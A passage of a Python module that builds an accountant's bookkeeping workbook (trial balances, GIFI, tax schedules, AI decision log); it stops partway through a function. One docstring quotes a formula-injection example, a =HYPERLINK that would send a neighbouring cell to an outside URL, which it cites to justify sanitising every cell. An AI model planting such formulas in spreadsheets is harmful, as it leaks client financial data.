"""The completed bookkeeping workbook.

Core workflow item 5 names eleven sections, and they are all here as sheets, in the order
the spec lists them. The journal-entry sheet carries exactly the columns the spec names:
date, account name, account code, debit, credit, description, source document, AI
confidence, review status.

Three things about the output are deliberate.

**It is a working paper, not a report.** An accountant will open this, sort it, filter it,
and paste from it. So amounts are written as numbers with an accounting format rather than
as pre-formatted strings, dates are left as text in ISO form (the model's dates are not
reliably parseable and inventing a date is worse than showing what was said), and every
sheet has a frozen header row and an autofilter.

**Nothing is hidden.** The unreadable files, the open flags, the failed validation checks
and the low-confidence decisions all appear in the workbook even when — especially when —
the package is not fit to upload. A reviewer's first question is "what did it not manage
to do", and a workbook that only showed the successes would make that question
unanswerable.

**It states its own status.** The engagement summary says whether the package passed
validation and whether it has been approved. A file that leaves this system can be
forwarded, and it must not be possible to mistake an unvalidated draft for a finished one.
"""

from __future__ import annotations

import io
import logging
from datetime import UTC, datetime
from decimal import Decimal

from openpyxl import Workbook
from openpyxl.styles import Alignment, Font, PatternFill
from openpyxl.utils import get_column_letter
from openpyxl.worksheet.worksheet import Worksheet
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.models.client import Client
from app.models.client_request import ClientRequest, ClientRequestStatus
from app.models.document import Document
from app.models.fiscal import FiscalPeriod
from app.models.prior_year import PriorYearPackage
from app.models.run import BookkeepingRun, FlagStatus
from app.output.safe_text import spreadsheet_safe
from app.services.cca import schedule_eight
from app.services.clients import effective_settings
from app.services.gifi import build as build_gifi
from app.services.schedule_one import (
    hst_reconciliation,
    shareholder_loan_watch,
)
from app.services.schedule_one import (
    reconciliation as schedule_one,
)
from app.services.sign_off import summary as sign_off_summary
from app.services.trial_balance import build_working, tie_out
from app.services.variance import compare as compare_variance

logger = logging.getLogger(__name__)

XLSX_CONTENT_TYPE = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"

# Accounting format: negatives in parentheses, blank for zero. Matches what a bookkeeper
# expects to see and what pastes cleanly into a working paper.
MONEY_FORMAT = '#,##0.00;(#,##0.00);""'
PERCENT_FORMAT = "0%"

_HEADER_FILL = PatternFill("solid", fgColor="1F3864")
_HEADER_FONT = Font(bold=True, color="FFFFFF")
_TITLE_FONT = Font(bold=True, size=14)
_WARN_FILL = PatternFill("solid", fgColor="FCE4D6")
_FAIL_FONT = Font(bold=True, color="9C0006")
_PASS_FONT = Font(color="006100")


def _sheet(workbook: Workbook, title: str) -> Worksheet:
    # Excel caps sheet names at 31 characters and rejects several punctuation marks.
    safe = title[:31]
    return workbook.create_sheet(safe)


def _write_headers(sheet: Worksheet, headers: list[str], row: int = 1) -> None:
    for column, heading in enumerate(headers, start=1):
        cell = sheet.cell(row=row, column=column, value=heading)
        cell.fill = _HEADER_FILL
        cell.font = _HEADER_FONT
        cell.alignment = Alignment(vertical="center", wrap_text=True)
    sheet.freeze_panes = sheet.cell(row=row + 1, column=1)
    if headers:
        sheet.auto_filter.ref = (
            f"A{row}:{get_column_letter(len(headers))}{max(row, sheet.max_row)}"
        )


def _autosize(sheet: Worksheet, maximum: int = 60) -> None:
    """Approximate column widths from content. Excel has no autofit through openpyxl."""
    widths: dict[int, int] = {}
    for row in sheet.iter_rows():
        for cell in row:
            if cell.value is None:
                continue
            length = len(str(cell.value))
            widths[cell.column] = min(max(widths.get(cell.column, 0), length + 2), maximum)
    for column, width in widths.items():
        sheet.column_dimensions[get_column_letter(column)].width = width


def _kv(sheet: Worksheet, row: int, label: str, value: object) -> int:
    sheet.cell(row=row, column=1, value=label).font = Font(bold=True)
    sheet.cell(row=row, column=2, value=value)
    return row + 1


def _money(value: Decimal | None) -> float | None:
    """Excel stores numbers as floats; keep the Decimal until the last moment."""
    if value is None:
        return None
    return float(value)


def build_workbook(db: Session, run: BookkeepingRun, validation: dict) -> bytes:
    """Render one run as a workbook. Returns the .xlsx bytes.

    `validation` is passed in rather than read off the run because the gate is re-evaluated
    at generation time — flags get resolved after a run finishes, and a workbook that
    reported the run's original verdict would be stale the moment anyone did any work.
    """
    workbook = Workbook()
    workbook.remove(workbook.active)  # drop the default sheet

    client = db.scalar(select(Client).where(Client.client_ref == run.client_ref))
    package = (
        db.get(PriorYearPackage, run.prior_year_package_id)
        if run.prior_year_package_id
        else None
    )
    documents = list(
        db.scalars(
            select(Document)
            .where(
                Document.work_item_ref == run.work_item_ref,
                Document.is_deleted.is_(False),
            )
            .order_by(Document.received_at)
        )
    )

    _engagement_summary(workbook, db, run, client, package, validation)
    _source_files(workbook, documents)
    _prior_year_reference(workbook, db, package)
    _current_year_detail(workbook, run, documents)
    _account_classifications(workbook, run)
    _journal_entries(workbook, run)
    _working_trial_balance(workbook, db, run)
    # Resolved here rather than passed in: the thresholds are a property of the client,
    # and every caller of this function would otherwise have to look them up first.
    _prior_year_variance(workbook, db, run, effective_settings(db, run.client_ref))
    _gifi_trial_balance(workbook, db, run)
    _tax_worksheets(workbook, db, run)
    _missing_items(workbook, db, run)
    _ai_decision_log(workbook, run)
    _human_review_notes(workbook, run)
    _validation_checks(workbook, validation)
    _final_summary(workbook, run, validation)

    _neutralise_formulas(workbook)

    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def _neutralise_formulas(workbook: Workbook) -> None:
    """Stop any cell being read as a formula when the workbook is opened.

    Nearly every string in here started outside the firm — a payee reference from a bank
    statement, an account name the model derived from one, a filename a client chose — and
    an accountant is going to open this in Excel. A description of
    `=HYPERLINK("https://…?d="&A1,"Invoice")` would become a live link exfiltrating the
    cell beside it.

    Swept once over the finished workbook rather than applied at each write, because there
    are a hundred writes and one of them would eventually be added without it.
    """
    for sheet in workbook.worksheets:
        for row in sheet.iter_rows():
            for cell in row:
                safe = spreadsheet_safe(cell.value)
                if safe is not cell.value:
                    cell.value = safe


def _working_trial_balance(workbook: Workbook, db: Session, run: BookkeepingRun) -> None:
    """The year-end working paper: unadjusted, adjustments, adjusted.

    This is the sheet an accountant actually works from, and the one everything downstream
    is built on — financial statements, the GIFI mapping, the T2. Journal entries on their
    own cannot be reconciled to anything; against the client's own trial balance they can.

    Only entries a reviewer has approved are included. A package prepared for upload should
    reflect the work that was accepted, not everything that was proposed.
    """
    sheet = _sheet(workbook, "7. Working trial balance")
    working = build_working(db, run, approved_only=True)
    tie = tie_out(db, run.client_ref, _run_period(db, run))

    row = 1
    if working.notes or not working.has_unadjusted:
        for note in working.notes:
            sheet.cell(row=row, column=1, value=note).font = Font(italic=True)
            row += 1
        row += 1

    # The opening tie-out sits above the trial balance because it is the first thing an
    # accountant checks and the one that invalidates everything below it when it fails.
    sheet.cell(row=row, column=1, value="Opening balances").font = Font(bold=True)
    sheet.cell(row=row, column=2, value=tie.summary)
    row += 1
    if tie.checked and not tie.agrees:
        for difference in tie.differences[:50]:
            sheet.cell(
                row=row,
                column=2,
                value=f"{difference.account_code} {difference.account_name}",
            )
            opening = sheet.cell(row=row, column=3, value=_money(difference.opening))
            prior = sheet.cell(row=row, column=4, value=_money(difference.prior_closing))
            out = sheet.cell(row=row, column=5, value=_money(difference.difference))
            for cell in (opening, prior, out):
                cell.number_format = MONEY_FORMAT
            row += 1
    row += 1

    header_row = row
    _write_headers(
        sheet,
        [
            "Code", "Account", "Type",
            "Unadjusted Dr", "Unadjusted Cr",
            "Adjustments Dr", "Adjustments Cr",
            "Adjusted Dr", "Adjusted Cr",
        ],
        row=header_row,
    )
    row += 1

    for line in working.lines:
        sheet.cell(row=row, column=1, value=line.account_code)
        sheet.cell(row=row, column=2, value=line.account_name)
        sheet.cell(row=row, column=3, value=line.account_type.value if line.account_type else "")
        amounts = [
            line.unadjusted_debit, line.unadjusted_credit,
            line.adjustment_debit, line.adjustment_credit,
            line.adjusted_debit, line.adjusted_credit,
        ]
        for offset, amount in enumerate(amounts, start=4):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
        row += 1

    if working.lines:
        sheet.cell(row=row, column=2, value="Total").font = Font(bold=True)
        totals = [
            working.unadjusted_debit, working.unadjusted_credit,
            working.adjustment_debit, working.adjustment_credit,
            working.adjusted_debit, working.adjusted_credit,
        ]
        for offset, amount in enumerate(totals, start=4):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
            cell.font = Font(bold=True)
        row += 2

        # Stated rather than left for the reader to add up: a trial balance that does not
        # balance is the single most important fact about it.
        sheet.cell(
            row=row,
            column=2,
            value=(
                "The adjusted trial balance balances."
                if working.balances
                else f"The adjusted trial balance does NOT balance. Out by {working.out_by}."
            ),
        ).font = Font(bold=True)

    _autosize(sheet)


def _prior_year_variance(
    workbook: Workbook, db: Session, run: BookkeepingRun, resolved
) -> None:
    """What moved against last year, and by how much.

    Spec item 9 asks for a comparison against the prior year. The engine raises flags for
    the accounts that cross the threshold; this is the whole comparison, so a reviewer can
    see what was examined rather than only what was complained about — the same reason the
    validation sheet lists passing checks.
    """
    sheet = _sheet(workbook, "8. Prior-year variance")
    report = compare_variance(
        db,
        run,
        threshold_amount=resolved.variance_threshold_amount,
        threshold_percent=resolved.variance_threshold_percent,
    )

    sheet.cell(row=1, column=1, value="Comparison").font = Font(bold=True)
    sheet.cell(row=1, column=2, value=report.summary)
    sheet.cell(row=2, column=1, value="Thresholds").font = Font(bold=True)
    sheet.cell(
        row=2,
        column=2,
        value=(
            f"Flagged when an account moved at least {report.threshold_amount} "
            f"AND at least {report.threshold_percent}%. Both must be exceeded."
        ),
    )

    if not report.checked:
        _autosize(sheet)
        return

    _write_headers(
        sheet,
        ["Code", "Account", "Prior year", "This year", "Change", "%", "Note"],
        row=4,
    )
    row = 5
    for line in report.flagged:
        sheet.cell(row=row, column=1, value=line.account_code)
        sheet.cell(row=row, column=2, value=line.account_name)
        for offset, amount in enumerate((line.prior, line.current, line.change), start=3):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
        sheet.cell(row=row, column=6, value=float(line.percent) if line.percent else None)
        sheet.cell(
            row=row,
            column=7,
            value=(
                "New account this year"
                if line.is_new_account
                else "No balance this year" if line.disappeared else ""
            ),
        )
        row += 1

    if not report.flagged:
        sheet.cell(row=5, column=2, value="Nothing crossed the threshold.")

    _autosize(sheet)


def _gifi_trial_balance(workbook: Workbook, db: Session, run: BookkeepingRun) -> None:
    """The adjusted trial balance restated by GIFI code.

    This is the sheet that goes into the tax software. Unmapped accounts are listed at the
    bottom rather than dropped: a GIFI total that silently excludes three accounts is worse
    than one that names them.
    """
    sheet = _sheet(workbook, "9. GIFI trial balance")
    report = build_gifi(db, run)

    _write_headers(sheet, ["GIFI", "Description", "Schedule", "Debit", "Credit", "Accounts"])
    row = 2
    for group in report.groups:
        sheet.cell(row=row, column=1, value=group.code)
        sheet.cell(row=row, column=2, value=group.label)
        sheet.cell(row=row, column=3, value=group.schedule)
        for offset, amount in enumerate((group.debit, group.credit), start=4):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
        sheet.cell(row=row, column=6, value=", ".join(group.accounts[:6]))
        row += 1

    if report.groups:
        sheet.cell(row=row, column=2, value="Total").font = Font(bold=True)
        for offset, amount in enumerate((report.total_debit, report.total_credit), start=4):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
            cell.font = Font(bold=True)
        row += 2

    if report.unmapped:
        sheet.cell(
            row=row,
            column=1,
            value=(
                f"{len(report.unmapped)} account(s) have no GIFI code and are NOT "
                "included in the totals above:"
            ),
        ).font = Font(bold=True)
        row += 1
        for label in report.unmapped:
            sheet.cell(row=row, column=2, value=label)
            row += 1
    elif report.groups:
        sheet.cell(row=row, column=1, value="Every account with a balance carries a GIFI code.")

    _autosize(sheet)


def _tax_worksheets(workbook: Workbook, db: Session, run: BookkeepingRun) -> None:
    """Schedule 8, Schedule 1, and the two year-end watches.

    Every figure here is either arithmetic or something a person confirmed. Where a
    Schedule 1 line has not been confirmed it says so on the row, because a provisional
    total presented as a final one is the single most misleading thing this workbook
    could contain.
    """
    period = _run_period(db, run)
    sheet = _sheet(workbook, "10. Tax worksheets")
    row = 1

    # --- Schedule 8 -------------------------------------------------------
    schedule = schedule_eight(db, run.client_ref, period)
    sheet.cell(row=row, column=1, value="Schedule 8 — capital cost allowance").font = Font(
        bold=True, size=12
    )
    row += 1
    if not schedule.pools:
        sheet.cell(row=row, column=1, value="No CCA pools are set up for this period.")
        row += 2
    else:
        _write_headers(
            sheet,
            [
                "Class", "Opening UCC", "Additions", "Disposals",
                "Rate %", "Maximum", "Claimed", "Closing UCC",
            ],
            row=row,
        )
        row += 1
        for pool in schedule.pools:
            sheet.cell(row=row, column=1, value=pool.class_code)
            amounts = (
                pool.opening_ucc, pool.additions, pool.disposals,
                None, pool.maximum_cca, pool.cca_claimed, pool.closing_ucc,
            )
            for offset, amount in enumerate(amounts, start=2):
                if amount is None:
                    sheet.cell(row=row, column=offset, value=float(pool.rate_percent))
                    continue
                cell = sheet.cell(row=row, column=offset, value=_money(amount))
                cell.number_format = MONEY_FORMAT
            row += 1
        sheet.cell(row=row, column=1, value="Total").font = Font(bold=True)
        for offset, amount in (
            (2, schedule.opening_ucc), (6, schedule.maximum_cca),
            (7, schedule.cca_claimed), (8, schedule.closing_ucc),
        ):
            cell = sheet.cell(row=row, column=offset, value=_money(amount))
            cell.number_format = MONEY_FORMAT
            cell.font = Font(bold=True)
        row += 1
        if schedule.claimed_less_than_maximum:
            sheet.cell(
                row=row,
                column=1,
                value=(
                    "Less than the maximum is being claimed — a deliberate decision, "
                    "recorded here."
                ),
            )
            row += 1
        row += 1

    # --- Schedule 1 -------------------------------------------------------
    report = schedule_one(db, run)
    heading = sheet.cell(
        row=row, column=1, value="Schedule 1 — accounting income to income for tax"
    )
    heading.font = Font(bold=True, size=12)
    row += 1
    sheet.cell(row=row, column=1, value=report.status)
    row += 2

    row = _kv(
        sheet, row, "Net income per the financial statements",
        _money(report.accounting_income),
    )
    row += 1
    _write_headers(sheet, ["Line", "Add / deduct", "Amount", "Confirmed", "Basis"], row=row)
    row += 1
    for item in report.items:
        sheet.cell(row=row, column=1, value=item.label)
        sheet.cell(row=row, column=2, value="add" if item.is_addition else "deduct")
        cell = sheet.cell(row=row, column=3, value=_money(item.amount))
        cell.number_format = MONEY_FORMAT
        sheet.cell(
            row=row,
            column=4,
            value=(
                f"{item.confirmed_by.email}" if item.is_confirmed and item.confirmed_by
                else "yes" if item.is_confirmed
                else "NOT CONFIRMED" if item.amount else ""
            ),
        )
        sheet.cell(row=row, column=5, value=item.basis)
        row += 1

    row += 1
    row = _kv(sheet, row, "Additions", _money(report.additions))
    row = _kv(sheet, row, "Deductions", _money(report.deductions))
    total = sheet.cell(row=row, column=1, value="Income for tax purposes")
    total.font = Font(bold=True)
    amount = sheet.cell(row=row, column=2, value=_money(report.income_for_tax))
    amount.font = Font(bold=True)
    amount.number_format = MONEY_FORMAT
    row += 2

    # --- The two watches --------------------------------------------------
    sheet.cell(row=row, column=1, value="Year-end watches").font = Font(bold=True, size=12)
    row += 1
    sheet.cell(row=row, column=1, value="Shareholder loan").font = Font(bold=True)
    sheet.cell(row=row, column=2, value=shareholder_loan_watch(db, run).summary)
    row += 1
    sheet.cell(row=row, column=1, value="HST").font = Font(bold=True)
    sheet.cell(row=row, column=2, value=hst_reconciliation(db, run).summary)

    _autosize(sheet)


def _run_period(db: Session, run: BookkeepingRun) -> FiscalPeriod | None:
    return db.get(FiscalPeriod, run.fiscal_period_id) if run.fiscal_period_id else None


# --- 1. Engagement summary ------------------------------------------------


def _engagement_summary(
    workbook: Workbook,
    db: Session,
    run: BookkeepingRun,
    client: Client | None,
    package: PriorYearPackage | None,
    validation: dict,
) -> None:
    sheet = _sheet(workbook, "1. Engagement summary")
    sheet.cell(row=1, column=1, value="Completed bookkeeping package").font = _TITLE_FONT

    passed = bool(validation.get("passed"))
    approved = run.approved_at is not None

    row = 3
    status_cell = sheet.cell(row=row, column=1, value="Status")
    status_cell.font = Font(bold=True)
    verdict = sheet.cell(
        row=row,
        column=2,
        value=(
            "Approved by a reviewer — cleared for upload"
            if approved
            else "PASSED validation — awaiting a reviewer"
            if passed
            else "NOT FIT FOR UPLOAD — see the validation checks sheet"
        ),
    )
    verdict.font = _PASS_FONT if (approved or passed) else _FAIL_FONT
    if not passed and not approved:
        verdict.fill = _WARN_FILL
    row += 2

    row = _kv(sheet, row, "Client", run.client_name or run.client_ref)
    row = _kv(sheet, row, "Client reference", run.client_ref)
    row = _kv(sheet, row, "Work item", run.work_item_title)
    row = _kv(sheet, row, "Work item reference", run.work_item_ref)
    if client:
        row = _kv(sheet, row, "Country", client.country)
        row = _kv(sheet, row, "Tax type", client.tax_type or "not specified")
        row = _kv(sheet, row, "Client type", client.client_type or "not specified")
        row = _kv(
            sheet, row, "Bookkeeping workflow",
            client.bookkeeping_workflow or "not specified",
        )
        row = _kv(sheet, row, "Fiscal year end", client.fiscal_year_end or "not specified")
    row += 1

    row = _kv(sheet, row, "Prior-year baseline", package.label if package else "none")
    row = _kv(sheet, row, "How it was chosen", run.baseline_reason)
    row += 1

    row = _kv(sheet, row, "Run", f"#{run.id}")
    row = _kv(sheet, row, "Prepared by", f"{run.model} (AI), reviewed by a person")
    row = _kv(sheet, row, "Started", run.started_at.isoformat(timespec="seconds"))
    row = _kv(
        sheet, row, "Finished",
        run.finished_at.isoformat(timespec="seconds") if run.finished_at else "did not finish",
    )
    row = _kv(sheet, row, "Review mode", run.review_mode)
    row = _kv(
        sheet, row, "Triggered by",
        run.triggered_by.email if run.triggered_by else "the scheduled worker",
    )
    row = _kv(
        sheet, row, "Approved by",
        run.approved_by.email if run.approved_by else "not yet approved",
    )
    # Who prepared, reviewed and took responsibility. `Approved by` above records only
    # that somebody said yes; this is the record a quality review or a successor
    # accountant actually asks for.
    row = _kv(sheet, row, "Signed off", sign_off_summary(db, run))
    row += 1

    row = _kv(sheet, row, "Documents considered", run.documents_considered)
    row = _kv(sheet, row, "Prior-year documents", run.prior_year_documents)
    row = _kv(sheet, row, "Documents that could not be read", run.documents_unreadable)
    row = _kv(sheet, row, "Journal entries prepared", len(run.journal_entries))
    row = _kv(sheet, row, "Decisions recorded", len(run.decisions))
    row = _kv(
        sheet, row, "Flags still open",
        len([flag for flag in run.flags if flag.status is FlagStatus.OPEN]),
    )
    threshold = sheet.cell(row=row, column=2)
    row = _kv(sheet, row, "Confidence threshold", _money(run.confidence_threshold))
    threshold.number_format = PERCENT_FORMAT
    row = _kv(sheet, row, "Average confidence", _money(run.average_confidence))
    row += 1

    sheet.cell(row=row, column=1, value="This package was prepared by an AI system and is "
               "not a tax filing or a professional opinion.").font = Font(italic=True)

    _autosize(sheet)


# --- 2. Source file list --------------------------------------------------


def _source_files(workbook: Workbook, documents: list[Document]) -> None:
    sheet = _sheet(workbook, "2. Source files")
    headers = [
        "File name", "Kind", "Source", "Received", "Size (bytes)", "Content type",
        "SHA-256", "Status",
    ]
    _write_headers(sheet, headers)

    for index, document in enumerate(documents, start=2):
        sheet.cell(row=index, column=1, value=document.filename)
        sheet.cell(row=index, column=2, value=document.kind.value.replace("_", " "))
        sheet.cell(row=index, column=3, value=document.source.value)
        sheet.cell(row=index, column=4, value=document.received_at.isoformat(timespec="seconds"))
        sheet.cell(row=index, column=5, value=document.size_bytes)
        sheet.cell(row=index, column=6, value=document.content_type)
        # The hash is here so a reader can verify the file this package was built from is
        # the file still held — that is what makes the audit trail checkable rather than
        # merely present.
        sheet.cell(row=index, column=7, value=document.sha256)
        sheet.cell(row=index, column=8, value="deleted" if document.is_deleted else "held")

    _write_headers(sheet, headers)
    _autosize(sheet)


# --- 3. Prior-year reference summary --------------------------------------


def _prior_year_reference(
    workbook: Workbook, db: Session, package: PriorYearPackage | None
) -> None:
    sheet = _sheet(workbook, "3. Prior-year reference")

    if package is None:
        sheet.cell(
            row=1, column=1,
            value="No prior-year baseline was available for this engagement.",
        ).font = _FAIL_FONT
        sheet.cell(
            row=2, column=1,
            value="Current-year treatment could not be checked against a prior year.",
        )
        _autosize(sheet)
        return

    row = _kv(sheet, 1, "Package", package.label)
    row = _kv(sheet, row, "Tax year", package.tax_year or "not recorded")
    row = _kv(sheet, row, "Source", package.source.value.replace("_", " "))
    row = _kv(sheet, row, "From work item", package.source_work_item_title or "—")
    row = _kv(
        sheet, row, "Period end",
        package.period_end.date().isoformat() if package.period_end else "not recorded",
    )
    row = _kv(sheet, row, "Pinned", "yes" if package.is_pinned else "no")
    if package.is_pinned and package.pinned_by:
        row = _kv(sheet, row, "Pinned by", package.pinned_by.email)
    if package.notes:
        row = _kv(sheet, row, "Notes", package.notes)

    row += 2
    headers = ["File name", "Role", "Content type", "Readable", "If not, why"]
    _write_headers(sheet, headers, row=row)

    # Imported here rather than at module scope: reading a document pulls bytes out of the
    # store, and the workbook module should not drag that dependency into every import.
    from app.extraction import extract_document

    data_row = row + 1
    for membership in package.documents:
        document = membership.document
        if document is None:
            continue
        content = extract_document(document)
        sheet.cell(row=data_row, column=1, value=document.filename)
        sheet.cell(row=data_row, column=2, value=membership.role or "—")
        sheet.cell(row=data_row, column=3, value=document.content_type)
        readable = sheet.cell(row=data_row, column=4, value="yes" if content.readable else "no")
        if not content.readable:
            readable.font = _FAIL_FONT
        sheet.cell(row=data_row, column=5, value=content.reason)
        data_row += 1

    _autosize(sheet)


# --- 4. Current-year bookkeeping detail -----------------------------------


def _current_year_detail(
    workbook: Workbook, run: BookkeepingRun, documents: list[Document]
) -> None:
    """Every journal line, flattened — the sheet an accountant actually works in.

    The journal-entries sheet groups by entry because that is how entries are posted. This
    one is one row per line, so it sorts by account and totals per account without anyone
    having to unpick the grouping first.
    """
    sheet = _sheet(workbook, "4. Current-year detail")
    headers = [
        "Date", "Account code", "Account name", "Debit", "Credit", "Description",
        "Entry memo", "Source document", "AI confidence", "Review status",
    ]
    _write_headers(sheet, headers)

    row = 2
    for entry in run.journal_entries:
        for line in entry.lines:
            sheet.cell(row=row, column=1, value=entry.entry_date)
            sheet.cell(row=row, column=2, value=line.account_code)
            sheet.cell(row=row, column=3, value=line.account_name)
            debit = sheet.cell(row=row, column=4, value=_money(line.debit))
            debit.number_format = MONEY_FORMAT
            credit = sheet.cell(row=row, column=5, value=_money(line.credit))
            credit.number_format = MONEY_FORMAT
            sheet.cell(row=row, column=6, value=line.description)
            sheet.cell(row=row, column=7, value=entry.memo)
            sheet.cell(row=row, column=8, value=entry.source_document_name)
            confidence = sheet.cell(row=row, column=9, value=_money(entry.confidence))
            confidence.number_format = PERCENT_FORMAT
            sheet.cell(row=row, column=10, value=entry.review_status.value)
            row += 1

    if row > 2:
        # Computed here rather than written as =SUM(). A live formula would recompute if
        # someone edited a cell, silently changing what this file says was prepared — and
        # this workbook is a record, not a calculator. It also means every string cell can
        # be swept for formula injection without having to tell my formulas apart from an
        # attacker's.
        totals = {
            4: sum((line.debit for entry in run.journal_entries for line in entry.lines),
                   Decimal("0")),
            5: sum((line.credit for entry in run.journal_entries for line in entry.lines),
                   Decimal("0")),
        }
        sheet.cell(row=row, column=3, value="Total").font = Font(bold=True)
        for column, value in totals.items():
            total = sheet.cell(row=row, column=column, value=_money(value))
            total.font = Font(bold=True)
            total.number_format = MONEY_FORMAT

    _write_headers(sheet, headers)
    _autosize(sheet)


# --- 5. Account classifications -------------------------------------------


def _account_classifications(workbook: Workbook, run: BookkeepingRun) -> None:
    """Accounts used, with what went to each — derived from the lines, not from the model.

    Deriving it means the sheet cannot disagree with the entries: if a line was booked to
    an account, that account appears here with that line's amounts in it.
    """
    sheet = _sheet(workbook, "5. Account classifications")
    headers = ["Account code", "Account name", "Lines", "Total debit", "Total credit",
               "Net", "Treatment and basis"]
    _write_headers(sheet, headers)

    totals: dict[tuple[str, str], dict] = {}
    for entry in run.journal_entries:
        for line in entry.lines:
            key = (line.account_code, line.account_name)
            bucket = totals.setdefault(
                key, {"lines": 0, "debit": Decimal("0"), "credit": Decimal("0")}
            )
            bucket["lines"] += 1
            bucket["debit"] += line.debit
            bucket["credit"] += line.credit

    # The model's stated treatment for an account, where it recorded one.
    basis_by_account = {
        decision.subject.removeprefix("Account: ").strip().lower(): (
            f"{decision.decision} — {decision.basis}" if decision.basis else decision.decision
        )
        for decision in run.decisions
        if decision.subject
    }

    row = 2
    for (code, name), bucket in sorted(totals.items(), key=lambda item: (item[0][0], item[0][1])):
        sheet.cell(row=row, column=1, value=code)
        sheet.cell(row=row, column=2, value=name)
        sheet.cell(row=row, column=3, value=bucket["lines"])
        for column, value in ((4, bucket["debit"]), (5, bucket["credit"])):
            cell = sheet.cell(row=row, column=column, value=_money(value))
            cell.number_format = MONEY_FORMAT
        net = sheet.cell(row=row, column=6, value=_money(bucket["debit"] - bucket["credit"]))
        net.number_format = MONEY_FORMAT
        sheet.cell(row=row, column=7, value=basis_by_account.get(name.strip().lower(), ""))
        row += 1

    _write_headers(sheet, headers)
    _autosize(sheet)


# --- 6. Journal entries ---------------------------------------------------


def _journal_entries(workbook: Workbook, run: BookkeepingRun) -> None:
    """The spec's required columns, exactly, grouped by entry with a per-entry total."""
    sheet = _sheet(workbook, "6. Journal entries")
    headers = [
        "Entry", "Date", "Account name", "Account code", "Debit", "Credit",
        "Description", "Source document", "AI confidence", "Review status",
    ]
    _write_headers(sheet, headers)

    row = 2
    for entry in run.journal_entries:
        first = row
        for line in entry.lines:
            sheet.cell(row=row, column=1, value=entry.id)
            sheet.cell(row=row, column=2, value=entry.entry_date)
            sheet.cell(row=row, column=3, value=line.account_name)
            sheet.cell(row=row, column=4, value=line.account_code)
            debit = sheet.cell(row=row, column=5, value=_money(line.debit))
            debit.number_format = MONEY_FORMAT
            credit = sheet.cell(row=row, column=6, value=_money(line.credit))
            credit.number_format = MONEY_FORMAT
            sheet.cell(row=row, column=7, value=line.description)
            sheet.cell(row=row, column=8, value=entry.source_document_name)
            confidence = sheet.cell(row=row, column=9, value=_money(entry.confidence))
            confidence.number_format = PERCENT_FORMAT
            sheet.cell(row=row, column=10, value=entry.review_status.value)
            row += 1

        label = sheet.cell(row=row, column=3, value=f"Entry {entry.id} total — {entry.memo}"[:200])
        label.font = Font(bold=True, italic=True)
        for column, value in ((5, entry.total_debit), (6, entry.total_credit)):
            total = sheet.cell(row=row, column=column, value=_money(value))
            total.font = Font(bold=True)
            total.number_format = MONEY_FORMAT
        if not entry.balances:
            marker = sheet.cell(row=row, column=7, value="DOES NOT BALANCE")
            marker.font = _FAIL_FONT
            marker.fill = _WARN_FILL
        row += 1
        del first  # grouping is by the Entry column; kept explicit for the reader

    _write_headers(sheet, headers)
    _autosize(sheet)


# --- 7. Missing items -----------------------------------------------------


def _missing_items(workbook: Workbook, db: Session, run: BookkeepingRun) -> None:
    """What the client still owes.

    Note the state column: it says whether an employee has actually contacted the client,
    because this system never does. A missing item that nobody has asked for is a different
    situation from one that has been chased, and the workbook should not blur them.
    """
    sheet = _sheet(workbook, "11. Missing items")
    headers = ["Item", "Period", "Requested from client", "Assigned to", "Raised"]
    _write_headers(sheet, headers)

    requests = list(
        db.scalars(
            select(ClientRequest)
            .where(ClientRequest.work_item_ref == run.work_item_ref)
            .order_by(ClientRequest.created_at)
        )
    )

    row = 2
    for request in requests:
        state = {
            ClientRequestStatus.DRAFT: "not yet sent to staff",
            ClientRequestStatus.SENT_TO_STAFF: "with a staff member to send",
            ClientRequestStatus.MARKED_SENT_TO_CLIENT: "sent to the client",
            ClientRequestStatus.RESOLVED: "provided by the client",
            ClientRequestStatus.CANCELLED: "cancelled",
        }.get(request.status, request.status.value)

        for item in request.missing_items or []:
            if not isinstance(item, dict):
                continue
            sheet.cell(row=row, column=1, value=str(item.get("description", "")))
            sheet.cell(row=row, column=2, value=str(item.get("period", "")))
            sheet.cell(row=row, column=3, value=state)
            sheet.cell(
                row=row, column=4,
                value=request.assigned_to.email if request.assigned_to else "unassigned",
            )
            sheet.cell(row=row, column=5, value=request.created_at.isoformat(timespec="seconds"))
            row += 1

    if row == 2:
        sheet.cell(row=2, column=1, value="Nothing outstanding.")

    _write_headers(sheet, headers)
    _autosize(sheet)


# --- 8. AI decision log ---------------------------------------------------


def _ai_decision_log(workbook: Workbook, run: BookkeepingRun) -> None:
    """Spec safeguard 2, field for field."""
    sheet = _sheet(workbook, "12. AI decision log")
    headers = [
        "Subject", "Decision", "Reasoning", "Basis (prior year or rule)",
        "Source document", "Confidence", "Automatic or human-approved", "Reviewed",
    ]
    _write_headers(sheet, headers)

    for row, decision in enumerate(run.decisions, start=2):
        sheet.cell(row=row, column=1, value=decision.subject)
        sheet.cell(row=row, column=2, value=decision.decision)
        sheet.cell(row=row, column=3, value=decision.reasoning)
        sheet.cell(row=row, column=4, value=decision.basis)
        sheet.cell(row=row, column=5, value=decision.source_document_name)
        confidence = sheet.cell(row=row, column=6, value=_money(decision.confidence))
        confidence.number_format = PERCENT_FORMAT
        sheet.cell(row=row, column=7, value=decision.origin.value.replace("_", " "))
        sheet.cell(
            row=row, column=8,
            value=decision.reviewed_at.isoformat(timespec="seconds")
            if decision.reviewed_at else "",
        )
        for column in (2, 3, 4):
            sheet.cell(row=row, column=column).alignment = Alignment(wrap_text=True, vertical="top")

    _write_headers(sheet, headers)
    _autosize(sheet, maximum=70)


# --- 9. Human review notes ------------------------------------------------


def _human_review_notes(workbook: Workbook, run: BookkeepingRun) -> None:
    """Flags and their resolutions, plus reviewer notes on individual entries.

    Everything here is internal (spec item 14). This workbook goes to the client's Karbon
    file, which is the firm's own record of the engagement — it is not sent to the client,
    and the flag content is written for a colleague.
    """
    sheet = _sheet(workbook, "13. Human review notes")
    headers = [
        "Type", "Blocking", "Title", "Detail", "Suggested action", "Source document",
